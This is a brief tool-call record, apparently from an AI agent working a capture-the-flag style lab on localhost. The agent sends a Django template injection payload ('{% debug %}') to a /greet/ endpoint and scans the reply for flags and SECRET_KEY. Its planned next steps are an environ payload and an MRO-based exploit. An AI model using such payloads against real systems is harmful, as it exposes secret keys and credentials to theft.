# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, fallback to environ payload if no flag","directly_call_identifier":"ssti_django_debug_settings_read","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Host: localhost:32816","method":"GET","query-params":"name={% debug %}","redirect-times":0,"regexp-match":"(?i)(flag\\{|SECRET_KEY|FLAG)","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32816/greet/"},"next_movements":[{"id":"ssti_mro_exploit","op":"doing"}]}
```

